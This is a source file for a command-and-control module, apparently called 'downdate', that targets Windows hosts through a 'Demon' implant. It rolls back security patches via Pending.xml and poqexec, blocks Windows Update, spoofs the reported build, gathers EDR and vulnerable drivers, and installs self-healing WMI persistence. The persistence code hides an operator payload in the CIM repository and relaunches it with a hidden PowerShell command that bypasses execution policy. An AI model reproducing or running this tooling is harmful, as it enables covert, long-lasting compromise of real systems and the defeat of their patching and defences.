        "};",
        "",
        "instance of CommandLineEventConsumer as $consumer",
        "{",
        '    Name = "%s";' % _mof_escape(name),
        '    CommandLineTemplate = "%s";' % _mof_escape(cmdline),
        "};",
        "",
        "instance of __FilterToConsumerBinding as $binding",
        "{",
        "    Filter = $filter;",
        "    Consumer = $consumer;",
        "};",
        "",
    ]
    return "\n".join(lines)


def dd_persist(demonID, *param):
    """Install / inspect / remove persistence backed by the WMI CIM repository (OBJECTS.DATA)."""
    demon = Demon(demonID)
    cfg = _parse_kv(
        demon, param,
        {
            "--status": "status", "--clean": "clean", "--remove-drop": "remove_drop",
            "--clean-cls": "clean_cls", "--dry-run": "dryrun",
        },
        {
            "--method": "method", "--file": "file", "--name": "name", "--interval": "interval",
            "--drop-path": "drop_path", "--cls": "cls", "--ns": "ns", "--key": "key",
            "--proc-name": "proc_name",
        },
    )
    if cfg is None:
        return False

    method = str(cfg.get("method") or "mof").lower()
    if method not in ("mof", "mofstore", "wmi"):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate persist: supported method is `mof` (got '%s')" % method)
        return False

    pos_cmds = {str(x).lower() for x in cfg["_pos"]}
    mode_status = bool(cfg.get("status")) or ("status" in pos_cmds)
    mode_clean = bool(cfg.get("clean")) or ("clean" in pos_cmds)

    name = str(cfg.get("name") or "WinModHost")
    ns = str(cfg.get("ns") or r"root\cimv2")
    cls = str(cfg.get("cls") or "CIM_VaultRecord")
    key = str(cfg.get("key") or name)
    drop_path = str(cfg.get("drop_path") or ("C:\\ProgramData\\%s.exe" % name))
    proc_name = str(cfg.get("proc_name") or os.path.splitext(drop_path.replace("/", "\\").split("\\")[-1])[0])

    # Strict identifier validation prevents breaking MOF/WQL/PowerShell quoting.
    if not re.match(r"^[A-Za-z0-9_-]{1,64}$", name):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --name must be 1..64 chars of [A-Za-z0-9_-]")
        return False
    if not re.match(r"^[A-Za-z0-9_.-]{1,64}$", key):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --key must be 1..64 chars of [A-Za-z0-9_.-]")
        return False
    if not re.match(r"^[A-Za-z_][A-Za-z0-9_]{0,127}$", cls):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --cls must be a valid CIM identifier ([A-Za-z_][A-Za-z0-9_]*)")
        return False
    if not re.match(r"^[A-Za-z0-9_\\]{1,120}$", ns) or "'" in ns or '"' in ns:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: invalid --ns")
        return False
    if "'" in drop_path or '"' in drop_path or "'" in proc_name or '"' in proc_name:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --drop-path and --proc-name must not contain quotes")
        return False

    try:
        interval = int(cfg.get("interval") or 60)
    except ValueError:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --interval must be an integer (10..3600)")
        return False
    if interval < 10 or interval > 3600:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: --interval out of range (10..3600 seconds)")
        return False

    # --- STATUS mode -------------------------------------------------------
    if mode_status:
        s_out, _ = _run_mofstore(demon, "downdate persist status sub", MS_CMD_SUB_STATUS, 0,
                                 r"root\subscription", cls, name, wait=60)
        m_sub = re.search(r"SUBSTATUS\t[^\t]+\t(\d+)\t(\d+)", s_out)
        f_ok = int(m_sub.group(1)) if m_sub else 0
        c_ok = int(m_sub.group(2)) if m_sub else 0
        r_out, _ = _run_mofstore(demon, "downdate persist status blob", MS_CMD_READ, 0,
                                 ns, cls, key, wait=60)
        m_meta = re.search(r"MOFMETA\t(\d+)\t([0-9a-fA-F]+)", r_out)
        demon.ConsoleWrite(
            demon.CONSOLE_INFO,
            "mof persist status name='%s':\n"
            "  WMI subscription (root\\subscription): filter=%s consumer=%s\n"
            "  Stored CIM payload (%s:%s key='%s'): %s" % (
                name, "PRESENT" if f_ok else "absent", "PRESENT" if c_ok else "absent",
                ns, cls, key,
                ("PRESENT size=%s bytes sha256=%s" % (m_meta.group(1), m_meta.group(2))) if m_meta else "absent"
            ),
        )
        return bool(f_ok and c_ok and m_meta)

    # --- CLEAN mode --------------------------------------------------------
    if mode_clean:
        wqls = [
            # Remove binding(s) referencing this filter or consumer (exact reference match).
            'SELECT __PATH FROM __FilterToConsumerBinding WHERE Filter = \'__EventFilter.Name="%s"\'' % name,
            'SELECT __PATH FROM __FilterToConsumerBinding WHERE Consumer = \'CommandLineEventConsumer.Name="%s"\'' % name,
            'SELECT __PATH FROM __EventFilter WHERE Name = "%s"' % name,
            'SELECT __PATH FROM CommandLineEventConsumer WHERE Name = "%s"' % name,
        ]
        total_deleted = 0
        for i, wql in enumerate(wqls, 1):
            b64w = base64.b64encode(wql.encode("utf-8")).decode("ascii")
            out, _ = _run_mofstore(demon, "downdate persist clean sub %d" % i, MS_CMD_DELETE_WQL_B64, 0,
                                   r"root\subscription", "", "", data_b64=b64w, wait=60)
            for m in re.finditer(r"DELETE_WQL_B64 done: deleted (\d+) instance\(s\), (\d+) failure\(s\)", out):
                total_deleted += int(m.group(1))
            demon.ConsoleWrite(demon.CONSOLE_INFO, "  clean WQL %d/%d: %s" % (
                i, len(wqls), (out.strip().splitlines() or ["(no output)"])[-1]))

        # Remove stored payload instance from CIM repository (keep class unless --clean-cls).
        flags = 1 if cfg.get("clean_cls") else 0  # F_CLEAN_ALL = 1 deletes instances + custom class
        c_out, _ = _run_mofstore(demon, "downdate persist clean blob", MS_CMD_CLEAN, flags,
                                 ns, cls, key, wait=60)
        for line in c_out.splitlines():
            if "CLEAN done" in line or line.startswith("[-]"):
                demon.ConsoleWrite(demon.CONSOLE_INFO, "  CIM cleanup: " + line)

        # Confirm subscription gone via pure C COM status.
        s_out, _ = _run_mofstore(demon, "downdate persist verify clean", MS_CMD_SUB_STATUS, 0,
                                 r"root\subscription", cls, name, wait=60)
        m_sub = re.search(r"SUBSTATUS\t[^\t]+\t(\d+)\t(\d+)", s_out)
        f_left = int(m_sub.group(1)) if m_sub else -1
        c_left = int(m_sub.group(2)) if m_sub else -1

        if cfg.get("remove_drop"):
            ok_rm, msg_rm = _mop_native_line(demonID, 'rm "%s"' % drop_path, wait=30)
            demon.ConsoleWrite(demon.CONSOLE_INFO, "  remove on-disk payload %s: %s" % (drop_path, "task sent (ok)" if ok_rm else "failed (%s)" % msg_rm))

        ok = (f_left == 0 and c_left == 0)
        demon.ConsoleWrite(demon.CONSOLE_INFO if ok else demon.CONSOLE_ERROR,
                           "downdate persist clean '%s' %s: subscription instances removed, filter_left=%d consumer_left=%d." % (
                               name, "OK" if ok else "INCOMPLETE", f_left, c_left))
        return ok

    # --- INSTALL mode ------------------------------------------------------
    fpath = cfg.get("file")
    if not fpath:
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
                           "downdate persist --method mof requires --file <local_payload.exe> (or --status / --clean --name NAME)")
        return False
    fpath = os.path.expanduser(fpath)
    if not os.path.isfile(fpath):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: local payload file not found on operator machine: %s" % fpath)
        return False
    raw = open(fpath, "rb").read()
    if not raw or len(raw) > 4 * 1024 * 1024:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "persist: payload size must be 1 byte .. 4 MB (got %d bytes)" % len(raw))
        return False

    # Consumer command: runs only when payload process is NOT already running (singleton guard).
    # Uses pure local WMI CIM read -> base64 decode -> write bytes to drop_path -> Start-Process.
    # Single quotes inside the PowerShell -Command string avoid nested-quote escaping problems.
    # Named mutex makes the check->extract->launch critical section atomic, preventing duplicate
    # process spawns when two close WMI timer events fire within milliseconds of each other.
    ps_cmd = (
        "powershell -NoProfile -W Hidden -EP Bypass -C \""
        "$m=New-Object Threading.Mutex($false,'Global\\MofPersist_%s');"
        "if($m.WaitOne(8000)){try{"
        "if(-not(Get-Process -Name '%s' -EA 0)){"
        "$o=Get-CimInstance -Namespace '%s' -ClassName %s | Where-Object {$_.Id -eq '%s'} | Select-Object -First 1;"
        "if($o){[IO.File]::WriteAllBytes('%s',[Convert]::FromBase64String($o.Data));"
        "Start-Process -FilePath '%s' -WindowStyle Hidden}}"
        "}finally{$m.ReleaseMutex()}}\""
        % (name, proc_name, ns, cls, key, drop_path, drop_path)
    )
    mof_text = _mof_persist_build_subscription_mof(name, ps_cmd, interval, event_ns=r"root\cimv2")

    sha = hashlib.sha256(raw).hexdigest()
    if cfg.get("dryrun"):
        demon.ConsoleWrite(demon.CONSOLE_INFO,
                           "downdate persist --method mof DRY-RUN (nothing written):\n"
                           "  payload: %s (%d bytes, sha256=%s)\n"
                           "  CIM store location: %s -> class %s key '%s'\n"
                           "  trigger: __EventFilter every %ds on Win32_LocalTime in root\\subscription\n"
                           "  drop/exec path: %s (only when process '%s' is not running)\n"
                           "  consumer command:\n    %s" % (
                               fpath, len(raw), sha, ns, cls, key, interval, drop_path, proc_name, ps_cmd))
        return True

    # Step 1: store binary payload in CIM repository (temp .mof compiled & deleted immediately).
    b64_payload = base64.b64encode(raw).decode("ascii")
    s_out, _ = _run_mofstore(demon, "downdate persist store payload", MS_CMD_STORE, 0,
                             ns, cls, key, data_b64=b64_payload, sha=sha, size_bytes=len(raw), wait=120)
    if "mofcomp exit code = 0" not in s_out:
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
                           "downdate persist: CIM payload store FAILED:\n%s" % s_out[-1500:])
        return False
    demon.ConsoleWrite(demon.CONSOLE_INFO,
                       "mof persist [1/3] payload stored in CIM repository: %s:%s key='%s' (%d bytes, sha256=%s)" % (
                           ns, cls, key, len(raw), sha))

    # Step 2: compile permanent WMI event subscription in root\subscription via inline MOF.
    mof_b64 = base64.b64encode(mof_text.encode("utf-8")).decode("ascii")
    m_out, _ = _run_mofstore(demon, "downdate persist install sub", MS_CMD_MOFCOMPILE_B64, 0,
                             r"root\subscription", "", "", data_b64=mof_b64, wait=120)
    if "mofcomp exit code = 0" not in m_out:
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
                           "downdate persist: subscription MOF compile FAILED (payload stored, subscription NOT created):\n%s" % m_out[-1500:])
        return False
    demon.ConsoleWrite(demon.CONSOLE_INFO,
                       "mof persist [2/3] permanent WMI event subscription compiled (temp .mof deleted, no AUTORECOVER).")

    # Step 3: confirm subscription + stored blob presence via C COM (no PowerShell).
    s_out2, _ = _run_mofstore(demon, "downdate persist verify sub", MS_CMD_SUB_STATUS, 0,
                              r"root\subscription", cls, name, wait=60)
    m_sub = re.search(r"SUBSTATUS\t[^\t]+\t(\d+)\t(\d+)", s_out2)
    ok_sub = bool(m_sub and m_sub.group(1) == "1" and m_sub.group(2) == "1")
    demon.ConsoleWrite(
        demon.CONSOLE_INFO if ok_sub else demon.CONSOLE_ERROR,
        "mof persist [3/3] verify subscription filter=%s consumer=%s -> %s\n"
        "  Persistence ACTIVE: payload lives in OBJECTS.DATA; re-extracts to %s and starts within ~%ds "
        "whenever process '%s' is not running (survives reboot, process kill and file deletion).\n"
        "  Check:   downdate persist --method mof status --name %s\n"
        "  Remove:  downdate persist --method mof clean --name %s%s" % (
            (m_sub.group(1) if m_sub else "?"), (m_sub.group(2) if m_sub else "?"),
            "OK" if ok_sub else "CHECK MANUALLY",
            drop_path, interval, proc_name, name, name,
            " --clean-cls --remove-drop" if True else "")
    )
    return ok_sub


def dd_help(demonID, *_param):
    demon = Demon(demonID)
    demon.ConsoleWrite(demon.CONSOLE_INFO, HELP_TEXT)
    return True


def downdate_main(demonID, *param):
    """Single `downdate` command entry (used by GUI console and `downdate` bare key in MOP)."""
    p = list(param or [])
    sub = str(p[0]).lower() if p else "help"
    rest = p[1:] if p else []
    table = {
        "info": dd_info, "status": dd_info,
        "presets": dd_presets,
        "stage": dd_stage, "downgrade": dd_stage,
        "rollback": dd_rollback, "restore": dd_rollback,
        "collect": dd_collect,
        "spoof": dd_spoof, "setver": dd_spoof,
        "lockdown": dd_lockdown, "lock": dd_lockdown,
        "unlock": dd_unlock, "unl": dd_unlock,
        "persist": dd_persist, "persistence": dd_persist,
        "help": dd_help, "-h": dd_help, "--help": dd_help,
    }
    fn = table.get(sub)
    if fn is None:
        # allow `downdate --preset kernel ...` directly as stage shorthand
        if sub.startswith("--"):
            return dd_stage(demonID, *p)
        demon = Demon(demonID)
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown downdate subcommand %r — run: downdate help" % sub)
        return False
    return fn(demonID, *rest)


RegisterCommand(downdate_main, "", "downdate",
                "Windows Downdate (unpatch via Pending.xml/poqexec) + build spoof + driver collector",
                0, "[info|stage|rollback|collect|spoof|lockdown|unlock|presets|help] ...", "downdate info")

RegisterCommand(dd_info, "downdate", "info", "Show OS build (registry + RtlGetVersion), VBS, TI state and pending servicing state",
                0, "", "downdate info")
RegisterCommand(dd_stage, "downdate", "stage",
                "Stage file downgrade via Pending.xml/poqexec with suite-coherent WinSxS and backup (--confirm, --reboot optional)",
                0, "(--preset kernel|afd|hv|credguard|sk|kernel-suite | --file DST [--src SRC] | --pair SRC=DST) [--dry-run] [--reboot] --confirm",
                "downdate stage --preset afd --dry-run")
RegisterCommand(dd_rollback, "downdate", "rollback",
                "Restore backed-up files via poqexec and TrustedInstaller start type (--confirm)",
                0, "[--backup-dir DIR] [--reboot] [--reboot-timeout SEC] --confirm", "downdate rollback --confirm")
RegisterCommand(dd_collect, "downdate", "collect",
                "Collect drivers/DLLs (top100, byovd, AD CS, EDR .sys, all WinSxS versions) with SHA-256 verified downloads",
                0, "[--preset P (repeatable, incl. top100) | --file SPEC... | --find PATTERN] [--all] [--list] [--batch-size N] [--include S] [--exclude S] [--only-ext .sys] [--max-size MB] [--lib DIR] [--skip-existing] [--no-download] [--keep-staging]",
                "downdate collect --preset top100 --lib ./top100-lib")
RegisterCommand(dd_spoof, "downdate", "spoof",
                "Set or restore registry CurrentBuild/CurrentBuildNumber/UBR (cosmetic for winver/registry readers)",
                0, "(--build NUM --ubr NUM | --restore) [--dry-run] --confirm", "downdate spoof --build 22621 --ubr 3155 --dry-run")
RegisterCommand(dd_presets, "downdate", "presets", "List built-in stage and collect presets", 0, "", "")
RegisterCommand(dd_help, "downdate", "help", "Show downdate help", 0, "", "")
RegisterCommand(dd_persist, "downdate", "persist",
                "WMI CIM repository payload persistence (OBJECTS.DATA storage + permanent WMI event subscription, self-healing)",
                0, "--method mof (--file LOCAL.exe [--name N] [--interval S] [--drop-path P]) | status --name N | clean --name N [--clean-cls] [--remove-drop]",
                "downdate persist --method mof --file ./payload.exe --name WinModHost --confirm")
RegisterCommand(dd_lockdown, "downdate", "lockdown",
                "Strongly block Windows Update (Start=4 + ACL Deny on service keys + policies + stop)",
                0, "[--soft] [--dry-run] --confirm", "downdate lockdown --confirm")
RegisterCommand(dd_unlock, "downdate", "unlock",
                "Strongly restore Windows Update (strip any Deny ACLs, fix Start/policies/DLLs/tasks, no backup needed)",
                0, "[--light] [--clear-pending] [--dry-run] --confirm", "downdate unlock --confirm")

try:
    from maelstrom import RegisterModule
    RegisterModule("downdate", "Windows component downgrade via Pending.xml/poqexec + spoof + loot collector", "API Only",
                   "downdate [info|stage|rollback|collect|spoof|presets|help]", "downdate info", "")
except ImportError:
    pass
